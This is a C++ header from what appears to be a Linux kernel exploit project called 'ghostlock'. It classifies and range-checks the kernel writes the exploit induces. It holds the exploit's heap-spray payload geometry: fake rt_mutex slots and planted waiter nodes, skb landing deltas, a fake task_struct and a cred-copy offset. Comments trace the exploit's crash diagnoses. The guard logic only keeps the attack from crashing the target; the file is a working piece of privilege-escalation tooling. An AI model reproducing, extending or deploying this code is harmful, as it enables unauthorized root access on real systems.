#ifndef GHOSTLOCK_ATTACK_WRITE_GUARD_HPP
#define GHOSTLOCK_ATTACK_WRITE_GUARD_HPP

/* pass5: classification + fail-closed range check for every kernel write
 * target we induce. Pure arithmetic over caller-supplied spans so the same
 * verdicts run on the device and in the host tests; the session gathers the
 * spans (ExploitSession::classify_write). */

#include <cstddef>
#include <cstdint>

/* Deliberately kernel-free (no kernel/constants.hpp, no kernel/target.h): this
 * header is reachable from exploit_session.hpp -> pipeline.hpp, whose host
 * tests compile without -DTARGET_CONFIG_H. The direct-map bounds are passed
 * in by the session (ExploitSession::classify_write), which already carries
 * the kernel includes. */

namespace ghostlock::attack {
    /* Intended-region proof for one target: [base, base+span) is a region we
 * can account for exactly — the leaked child task_struct for W2/W3/VR
 * (every target there is child_task + a compile-time/profile-known offset),
 * or empty (base=0, span=0) when no such region applies. A direct-map target
 * without a covering proof is rejected: that is the H-C net for targets
 * computed off the direct-map alias base, which aliases all physical RAM
 * including user pages. */
    struct WriteTargetProof final {
        std::uintptr_t base = 0;
        std::uintptr_t span = 0;
    };

    /* klass is a short key=value token: zero-page | sprayed | image | struct |
 * direct-map-alias | other. reason is the short abort token. */
    struct WriteTargetVerdict final {
        const char *klass;
        bool allowed;
        const char *reason;
    };

    /* pass6, crash #11: empty_zero_page is the source page for every userspace
 * zero-fill fault (.bss/.data). Any store we induce into it (the former
 * lockzero slots) poisons every freshly faulted zero page system-wide, so the
 * zero page is a HARD-REJECT class. Size = kernel::PAGE_SIZE; kept as a local
 * constant so this header stays kernel-free. */
    inline constexpr std::uintptr_t kZeroPageSpan = 0x1000;

    [[nodiscard]] inline bool write_proof_covers(const WriteTargetProof &proof,
                                                 std::uintptr_t va,
                                                 std::size_t len) noexcept {
        if (proof.span == 0 || len == 0 || va < proof.base) return false;
        const std::uintptr_t off = va - proof.base;
        return off < proof.span && len <= proof.span - off;
    }

    /* pass6, crash #11: the fake-lock backing and its waiter-enqueue slots live
 * on the sprayed payload page (class=sprayed, covered by the spray span), NOT
 * on empty_zero_page. Each armed walk consumes one fresh 0x40 slot; the walk
 * leaves the lock acquired and its dead stack node enqueued (spinlock+tree at
 * +0..+0x20), so slot reuse would make the next walk spin on a locked
 * spinlock — the budget/rotation in select_stack_route keeps that fail-closed.
 *
 * Base 0x2000 is the free zone shared by BOTH payload layouts (computed from
 * the stamped regions: select/compact stamps end at +0xD40 — fake_task runs to
 * pi_blocked_on +0x938 — and the TCP fallback layout stamps +0xe80 lock,
 * +0x1180 waiter, +0x5800 fake_task, +0x6800 cred copy; everything outside
 * [+0x2000, +0x2AD0) is clear in each). It also clears the mm-template residue
 * zone at the page base (crash #9). */
    inline constexpr std::uintptr_t kSprayLockAreaBase = 0x2000;
    inline constexpr std::uintptr_t kSprayLockSlotStride = 0x40;
    /* rt_mutex dirty extent per slot: wait_lock + waiters rb_root/leftmost +
 * owner. */
    inline constexpr std::uintptr_t kSprayLockSlotSpan = 0x20;
    inline constexpr std::uint32_t kSprayLockSlotRotation = 64;

    [[nodiscard]] inline std::uintptr_t spray_lock_slot(std::uintptr_t page_base,
                                                        std::uint32_t slot) noexcept {
        return page_base + kSprayLockAreaBase +
               kSprayLockSlotStride * (slot & (kSprayLockSlotRotation - 1u));
    }

    /* pass6.5 (DIAGNOSIS10 §3): per-slot planted rt_mutex waiter nodes. One
 * node per slot (not shared): rt_mutex_top_waiter's BUG_ON(w->lock != lock)
 * requires node->lock == its own slot VA, and the slot rotates per attempt.
 * 64 nodes x 0x50 = 0x1400 at +0x3A00..+0x4E00: inside the free zone shared
 * by both payload layouts ([+0x11e8, +0x5800)), clear of the slot area
 * (+0x2000..+0x3000) and of every stamp (DIAGNOSIS10 §3). Sizes mirror
 * memory::kRtMutexHeaderBytes / kRtMutexWaiterNodeBytes (the plant test
 * asserts they agree). */
    inline constexpr std::uintptr_t kRtMutexNodeAreaBase = 0x3A00;
    inline constexpr std::uintptr_t kRtMutexNodeStride = 0x50;
    inline constexpr std::uintptr_t kRtMutexHeaderSize = 0x20;
    inline constexpr std::uintptr_t kRtMutexNodeSize = 0x50;

    [[nodiscard]] inline std::uintptr_t rt_mutex_node_va(std::uintptr_t page_base,
                                                        std::uint32_t slot) noexcept {
        return page_base + kRtMutexNodeAreaBase +
               kRtMutexNodeStride * (slot & (kSprayLockSlotRotation - 1u));
    }

    /* pass7.4 (DIAGNOSIS19 §3-§4): the ONE geometry authority for a spray-lock
     * slot. The planter's header stamp (rb_root.rb_node = node_va), the node
     * plant target, the deposit-path zerocheck/spec verification and the
     * arming identity ALL consume this pair, so a header field can never point
     * at bytes other than the node planted for the same slot index (the
     * header/node mismatch class walk-replay now flags pre-device). Derived
     * solely from the two primitives above - no second formula anywhere. */
    struct SlotGeometry final {
        std::uintptr_t slot_va = 0;
        std::uintptr_t node_va = 0;
    };

    [[nodiscard]] inline SlotGeometry slot_geometry(std::uintptr_t page_base,
                                                   std::uint32_t slot) noexcept {
        return SlotGeometry{spray_lock_slot(page_base, slot),
                            rt_mutex_node_va(page_base, slot)};
    }

    /* Inverse of spray_lock_slot: the rotation index a slot VA carries under
     * page_base. Span validity of the slot VA is the caller's range check
     * (fail-closed outside the sprayed span); this is pure index recovery. */
    [[nodiscard]] inline std::uint32_t slot_index(std::uintptr_t page_base,
                                                 std::uintptr_t slot_va) noexcept {
        return static_cast<std::uint32_t>(
                ((slot_va - page_base - kSprayLockAreaBase) /
                 kSprayLockSlotStride) &
                (kSprayLockSlotRotation - 1u));
    }

    /* pass6.1, trial-1 H1: the slot region is zero only if the reclaim
 * handshake landed a payload frag on its 4K page (the landing is per-4K-page
 * and unverified - DIAGNOSIS6.md §2). The one thing the code can read back is
 * the payload image itself (heap.skb_buffer), so before depositing we verify
 * that every source byte mapping to the candidate slot is zero and draw the
 * next fresh slot otherwise - never proceed with a non-zero slot. */
    inline constexpr std::size_t kSlotZeroOk = static_cast<std::size_t>(-1);
    /* The window is not representable in the payload (bounds) - fail closed. */
    inline constexpr std::size_t kSlotZeroUnknown = static_cast<std::size_t>(-2);

    /* Offset of the first nonzero byte, or kSlotZeroOk when all zero. */
    [[nodiscard]] inline std::size_t slot_region_first_nonzero(const void *window,
                                                               std::size_t len) noexcept {
        const auto *p = static_cast<const unsigned char *>(window);
        for (std::size_t i = 0; i < len; i++) {
            if (p[i] != 0) return i;
        }
        return kSlotZeroOk;
    }

    /* pass6.5 (DIAGNOSIS10 §3): the slot's source window now carries the
 * planted rt_mutex header (memory::build_rt_mutex_header output), not
 * zeros. A healthy window matches the plant exactly: the first exp_len bytes
 * equal `expected`, the rest of the slot stride is zero padding. Returns the
 * first differing byte offset within the window, or kSlotZeroOk. */
    [[nodiscard]] inline std::size_t slot_window_first_mismatch(
            const void *window, std::size_t len,
            const void *expected, std::size_t exp_len) noexcept {
        if (window == nullptr || expected == nullptr) return kSlotZeroUnknown;
        const auto *w = static_cast<const unsigned char *>(window);
        const auto *e = static_cast<const unsigned char *>(expected);
        if (exp_len > len) return kSlotZeroUnknown;
        for (std::size_t i = 0; i < exp_len; i++) {
            if (w[i] != e[i]) return i;
        }
        for (std::size_t i = exp_len; i < len; i++) {
            if (w[i] != 0) return i;
        }
        return kSlotZeroOk;
    }

    /* Landing-convention mirrors of kernel::SKB_DATA_DELTA / ORDER3_SIZE
 * (kept kernel-free here; DIAGNOSIS6.md §2.1): the buffer offset that lands
 * at page offset P is P - delta, per chunk. The select/compact and TCP
 * payload layouts use different deltas and different stamp maps, so a slot
 * source window is scanned under BOTH conventions and BOTH chunk copies. */
    inline constexpr long long kPayloadDeltaSelect = -0xe80LL;
    inline constexpr long long kPayloadDeltaTcp = 0;
    inline constexpr std::size_t kPayloadChunkSize = 0x8000;
    inline constexpr std::size_t kPayloadChunks = 2;

    /* pass7.4 (DIAGNOSIS19 §4): build-time geometry contract for the single
     * source of truth above. The slot area and the node area are disjoint and
     * both fit inside one payload chunk for EVERY rotation index, and each
     * slot's dirty extent / node fits its stride - so slot_geometry's pair is
     * always representable and the header stamp can never alias another slot's
     * bytes. Any constant edit that breaks these fails the build. */
    static_assert(kSprayLockAreaBase + kSprayLockSlotStride * kSprayLockSlotRotation <=
                      kRtMutexNodeAreaBase,
                  "spray-lock slot area must stay clear of the node area");
    static_assert(kRtMutexNodeAreaBase +
                          kRtMutexNodeStride * kSprayLockSlotRotation <=
                      kPayloadChunkSize,
                  "node area must fit inside the payload chunk");
    static_assert(kSprayLockSlotSpan <= kSprayLockSlotStride &&
                      kRtMutexHeaderSize <= kSprayLockSlotStride,
                  "slot dirty extent must fit the slot stride");
    static_assert(kRtMutexNodeSize <= kRtMutexNodeStride,
                  "planted node must fit the node stride");

    /* pass6.5: a source window under the ACTIVE landing delta across both
 * chunk copies, compared against the planted image. Returns the first
 * mismatch offset (window-relative), kSlotZeroOk when every copy matches,
 * kSlotZeroUnknown when a window is not representable in the payload. */
    [[nodiscard]] inline std::size_t source_window_first_mismatch(
            const void *payload, std::size_t payload_len,
            long long payload_delta, std::uintptr_t page_off,
            std::size_t window_len,
            const void *expected, std::size_t exp_len) noexcept {
        if (payload == nullptr) return kSlotZeroUnknown;
        const auto *buf = static_cast<const unsigned char *>(payload);
        for (std::size_t chunk = 0; chunk < kPayloadChunks; chunk++) {
            const long long buf_off =
                    static_cast<long long>(page_off) - payload_delta +
                    static_cast<long long>(chunk) *
                            static_cast<long long>(kPayloadChunkSize);
            if (buf_off < 0 ||
                static_cast<unsigned long long>(buf_off) + window_len >
                        payload_len) {
                return kSlotZeroUnknown;
            }
            const std::size_t bad = slot_window_first_mismatch(
                    buf + static_cast<std::size_t>(buf_off),
                    window_len, expected, exp_len);
            if (bad != kSlotZeroOk) return bad;
        }
        return kSlotZeroOk;
    }

    struct LockSlotPick final {
        std::uintptr_t slot; /* 0 when no candidate passed */
        std::size_t bad_off; /* slot-relative first nonzero of the last reject */
        int attempts;        /* candidates examined */
        bool ok;
    };

    /* Bounded fail-closed slot selection: draw fresh slots (the draw callback
     * owns the rotation and the budget charge) and accept the first whose
     * source window passes `check_window` (returns the first bad byte offset
     * within the slot, or kSlotZeroOk; pass6.5: plant-match semantics, see
     * slot_source_first_mismatch). report_reject(slot, bad_off) fires once per
     * rejected candidate so the log keeps every attempt. */
    template<typename SlotDraw, typename CheckWindow, typename RejectReport>
    [[nodiscard]] inline LockSlotPick pick_lock_slot(
            SlotDraw draw_slot,
            CheckWindow check_window, RejectReport report_reject,
            int max_attempts) noexcept {
        LockSlotPick out{0, kSlotZeroOk, 0, false};
        if (max_attempts <= 0) return out;
        for (int a = 0; a < max_attempts; a++) {
            const std::uintptr_t slot = draw_slot();
            if (slot == 0) {
                out.attempts = a;
                out.bad_off = kSlotZeroUnknown;
                return out;
            }
            out.attempts = a + 1;
            const std::size_t bad = check_window(slot);
            if (bad == kSlotZeroOk) {
                out.slot = slot;
                out.ok = true;
                return out;
            }
            out.bad_off = bad;
            report_reject(slot, bad);
        }
        return out;
    }

    /* Hierarchy (first match wins): zero-va -> zero-page (pass6 hard-reject,
 * before any admit — a zero-page target must never be admitted as image or
 * sprayed) -> sprayed page -> detected image span (the pass4 span-guard
 * pattern) -> intended-region proof -> true direct map (unproven => reject) ->
 * everything else (reject). Image span admission inherits pass4's known limit:
 * the 256 MB span is wider than the real image, so it alone does not prove
 * non-user physical RAM; the sprayed and struct proofs are exact. zero_base is
 * the resolved empty_zero_page alias (0 = unknown/disabled: the check is then
 * inactive, zero-va still rejects VA 0). */
    [[nodiscard]] inline WriteTargetVerdict classify_write_target(
            std::uintptr_t va, std::size_t len,
            std::uintptr_t img_lo, std::uintptr_t img_hi,
            std::uintptr_t spray_lo, std::uintptr_t spray_hi,
            std::uintptr_t map_lo, std::uintptr_t map_hi,
            std::uintptr_t zero_base,
            const WriteTargetProof &proof) noexcept {
        if (va == 0 || len == 0) return {"other", false, "zero-va"};
        if (zero_base != 0) {
            /* Reject any overlap of [va, va+len) with [zero_base, zero_base+0x1000),
         * overflow-free: a target starting inside, or a span reaching in. */
            const bool starts_inside =
                    va >= zero_base && va - zero_base < kZeroPageSpan;
            const bool spans_into =
                    va < zero_base && len > zero_base - va;
            if (starts_inside || spans_into) {
                return {"zero-page", false, "zero-page-shared"};
            }
        }
        if (spray_hi > spray_lo && va >= spray_lo && va < spray_hi &&
            len <= spray_hi - va) {
            return {"sprayed", true, ""};
        }
        if (img_lo >= map_lo && img_hi > img_lo &&
            va >= img_lo && va < img_hi && len <= img_hi - va) {
            return {"image", true, ""};
        }
        if (write_proof_covers(proof, va, len)) return {"struct", true, ""};
        if (va > map_lo && va < map_hi) {
            return {"direct-map-alias", false, "unproven"};
        }
        return {"other", false, "out-of-range"};
    }
} // namespace ghostlock::attack

#endif // GHOSTLOCK_ATTACK_WRITE_GUARD_HPP
